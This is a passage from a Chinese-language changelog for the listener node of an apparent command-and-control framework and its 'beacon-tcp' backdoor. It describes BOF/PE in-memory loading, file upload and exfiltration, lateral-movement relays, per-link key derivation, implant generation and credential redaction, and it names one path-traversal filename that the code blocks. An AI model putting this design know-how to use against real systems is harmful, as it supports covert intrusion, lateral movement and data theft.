  杀的是 OS 线程，插件 goroutine 的 `defer` 不会执行，释放会话位的代码永远
  跑不到——之后所有 BOF/PE 任务都被「另一个 bof/pe 插件仍在执行」拒绝。
  现在会话位的释放由 kill 侧主动完成（`sync.Once` 保护与正常结束两条路径的
  竞争），并在 kill 成功后把条目从运行中列表里摘除。规范 §3.5 要求
  「kill 释放会话位后 MUST 接受新任务」，现已实测满足。

## [1.3.0]

### Added

- **文件投递与回传（0xA5 / 0xA6）**：后门补齐文件面完整实现，节点在能力清单
  里声明 `host.file.upload` / `host.file.download`（基础清单 16 → 18 个操作；
  启用横向链路后合计 25 个）。
  - 0xA5 走**拉取**方向：按内容里的地址与一次性凭据直连文件节点（WS + 凭据
    握手 + fsproto v2 的 get/chunk/end），拉到内存后写入目标目录；
  - 0xA6 走**推送**方向：读本机文件后按 open/chunk/end 推给文件节点，返回对端
    生成的对象 key；
  - 两个方向的**路由槽不同**（RAPI[1] 插件拉取 vs RAPI[2] 推送回传），因此后门
    配置新增 `file_node.push_route`；未配置时 0xA6 如实回「未配置文件回传路由」，
    不拿取件路由顶替；
  - 落地名做路径段清洗（只取基名、拒绝 `.`/`..`/分隔符/盘符），防止
    `../../etc/cron.d/x` 这类名字把文件写出目标目录。

### Fixed

- **BOF 裸符号解析**（后门）：此前不带 `DLL$` 前缀的符号只搜 `msvcrt.dll` 与
  `kernel32.dll`，导致 `__imp_MessageBoxW`（user32）、裸 `strlen` 这类
  「链接期丢了模块信息」的导入全部解析失败——插件报「未解析符号」，看起来像
  后门不支持，实际是搜索面太窄。现在按 32 个系统 DLL 顺序扫描，并补齐：
  - CRT 别名表（`snprintf` ↔ `_snprintf`、`stricmp` ↔ `_stricmp` 等）；
  - 加载器内建符号（`__security_cookie` / `_fltused` / `__security_check_cookie`）；
  - 栈探测函数（`__chkstk` 各写法）与 `__C_specific_handler`。
  实机验证：`msgbox`（user32）与 `net-share`（裸 strlen + netapi32）在 Win7
  上均可加载执行。
- **进程快照缓存无上限**（节点）：0xA2 v2 快照按主机常驻内存，此前每次结果回写
  整份覆盖且不设上限，一台进程多的大主机就能让节点内存随心跳单调增长。现在按
  1 MiB 上限裁条目（保持合法 JSON 并标注 `truncated`）。
- **目录缓存无上限**（节点）：目录清单按路径累积，现在单条与每主机总量分别设
  4 MiB 上限；单条超限的清单整体拒绝（存半份会让前端渲染出错误的目录）。
- **Windows 上的构建闸门**（SDK Makefile）：`make vet` 在 Windows 主机会编译
  `plugin_windows.go` 并触发 unsafeptr 分析器，导致闸门恒红。现在对该文件做
  与其他内存加载器一致的作用域豁免（只关 unsafeptr，其余分析器照常），并在
  闸门里补上 `GOOS=windows` 的交叉 vet。
- **测试可移植性**：`TestServiceModConfig` / `TestConfigLifecycle` 的 0600 权限
  断言在 NTFS 上必然失败（权限位是合成的）；`TestLateralSmokeRealBeacon` 在
  Windows 上无法 exec 编译出的 ELF。前者改为仅在 POSIX 上断言，后者在 Windows
  上跳过（端到端链路仍由 Linux 上的 `make check` 覆盖）。

## [1.2.0]

### Added

- **横向链路（`xt-lateral/v1`）**：实现 `listenerworker.LateralProvider` 的四个
  可选方法（`CreateLateralLink` / `RevokeLateralLink` / `ListLateralLinks` /
  `GetLateralTask`），并按配置开关声明 `lateral_v1` + `builder_v1`。能力清单
  相应增加 `host.lateral.list/create/start/close/remove` 与
  `implant.menu` / `implant.generate`；**未启用时不声明**（fail-closed，
  master 侧按「节点未升级」降级）。
  - **中继端点**：独立 TCP 端口（`lateral.listen`），父级后门拿 per-link
    `relay_key` 连上来，节点终止 xt-lateral/v1，把 stream 还原成连接交给
    **既有**的 XTLP 会话处理——叶子主机的任务队列、结果回写、在线判定与直连
    主机完全一致。
  - **密钥**：`link_key` 与 `relay_key` 由节点本地 `node_secret` 按
    `HMAC-SHA256(secret, 标签 || link_id)` 派生，per-link、256 位，不落表、
    不进日志、不进任何列表应答。
  - **主机归属**：叶子主机的 `lateral` 元数据（link_id / parent / root /
    depth / state）由节点按本地台账算出，**绝不采信后门自报**；父级链路
    结束后后代置 `orphaned` 而不是被删掉。
  - **载荷生成**：节点用 Go 工具链现场编译 beacon 源码树，把 per-link
    `link_key` 注入二进制（`-ldflags "-X main.embeddedConfig=…"`），再经
    `push_grants` 推文件节点。工具链或源码树缺失时菜单返回
    `available=false` + 可读原因，节点照常启动。
  - **形态偏差**：规范 §8.1 要求中继端点挂在 HTTP(S) 服务上（随机路径
    WebSocket），本节点是 XTLP/1 over TCP、没有 HTTP 服务面，因此中继端点
    是独立 TCP 端口，0xB6 第 3 段写作 `tcp://<host>:<port>/<route>`。
    随机路由、per-link 凭据、常数时间比较、伪装响应与状态机语义不变。
    详见 `README.md` §6.3。

## [1.1.0]

### Fixed

- **长任务不再丢结果、主机不再掉线**（跨模块时序契约，最高优先级）：
  后门改成「任务在独立执行单元里跑、主循环继续 POLL」。此前后门领到任务就
  同步执行完再继续轮询，执行期间链路上一个帧都没有——监听器的会话读超时
  （在线窗口 + 宽限，sleep=5 时 90 秒）会先一步把链路拆掉，后果是
  结果写不回已关闭的连接（**结果永久丢失**）、任务永远停在「执行中」并占着
  队列槽位、主机在 master 侧被判离线。实测复现：任务下发后第 90 秒整
  会话被拆（`i/o timeout`）；修复后 120 秒的命令全程在线、结果正常回写。
- **结果帧不再超限丢包**：`Result.Encode` 增加相对单帧上限（1 MiB）的**聚合**
  预算校验，并提供 `FitToBudget` 裁剪。此前只有逐字段限额，多份带外数据
  （进程快照 + 目录清单）叠加可编码出 3 MiB 以上的帧，帧层直接报错——
  结果发不出去，任务卡死。目录清单另加条目数与字节数上限。
- **凭据脱敏补齐横向与令牌任务**：0xB6 的 `relay_key`、0xB8 的登录凭据与
  PULL 凭据、0xB9 的 b64 口令此前原样进任务日志。段数与该任务合法形态不符
  时改为 fail-closed（第 2 段起全脱敏）——凭据落在哪个下标无法判断时，
  宁可少显示也不泄漏。
- **断链后未回结果的任务会重新派发**：旧会话断开时 `clearSession` 已把会话
  摘掉，新连接进来时「旧会话」已是 nil，只按「旧会话是否存在」重置会漏掉
  它们——任务永远停在「执行中」，并一直占着队列槽位（上限 50 条），攒满后
  `SendCommand` 直接回「任务队列已满」。
- **新连接能真正顶掉旧连接**：`upsertHost` 会直接覆盖台账里的会话指针，
  之后再取旧会话只会拿到新会话自己，「顶掉旧连接」的逻辑从未生效。现在在
  覆盖前取出旧会话并关闭它。
- **进程快照先归一 UTF-8 再进 proto**：中文 Windows 的进程名是 GBK，
  非法 UTF-8 会让整个 `ListHosts` / `GetHostInfo` 序列化失败——master 那边
  表现为「节点故障」，一次坏快照就能把活节点标成死的。结果正文此前已归一，
  进程快照漏了。
- **`--set listen=` 对数据面生效**：首次运行（`--init`）时 SDK 配置尚不存在，
  数据面监听地址会落成缺省端口；之后 `tcp.json` 的优先级又高于 SDK 配置，
  运维设的端口被无声忽略。现在首次生成 `tcp.json` 时就用 `--set listen=`。
- **`plugin list` 按后门能力下发**：后门没声明 `plugin_ctl_v1` 就不实现
  0xAB，此前监听器照发不误，操作员拿到的是一个必然失败的入口。

### Changed

- **`beacon_id` 派生不再掺入运行账户**：此前按
  `SHA-256(hostname|user|machine)` 派生，后门以 SYSTEM 计划任务运行时与
  交互式会话账户不同 → 同一台机器在台账里变成两台主机。现在只按
  `hostname|machine` 派生。**升级后 `beacon_id` 会变**，需要清理台账里的
  旧记录。
- **会话写侧串行化**：`Session.Write` 的序号自增与帧写出在同一把锁内完成。
  序号一旦重复就等于在同一把密钥下复用 GCM nonce——那会泄漏明文异或关系
  并让伪造帧变得可行。
- **插件与命令的执行上限保持不变**（命令 120 秒、插件 60/120 秒），
  但执行期间不再阻塞心跳。

### Added

- 节点自有版本号（`VERSION`）与变更记录（本文件），`GetStatus.version`
  上报本节点版本而不是 SDK 版本——master 按 `spec` 与自述能力判定，
  第三方节点没有独立版本就没法区分 `tcp/v1` 的小版本。

## [1.0.0]

- 首个可交付版本：`kind=listener` / `spec=tcp/v1`，XTLP/1 线协议，
  9 个必需方法 + `ListHostsPaged` / `ConsoleExec` / `HostExec`，
  配套 `beacon-tcp` 后门。
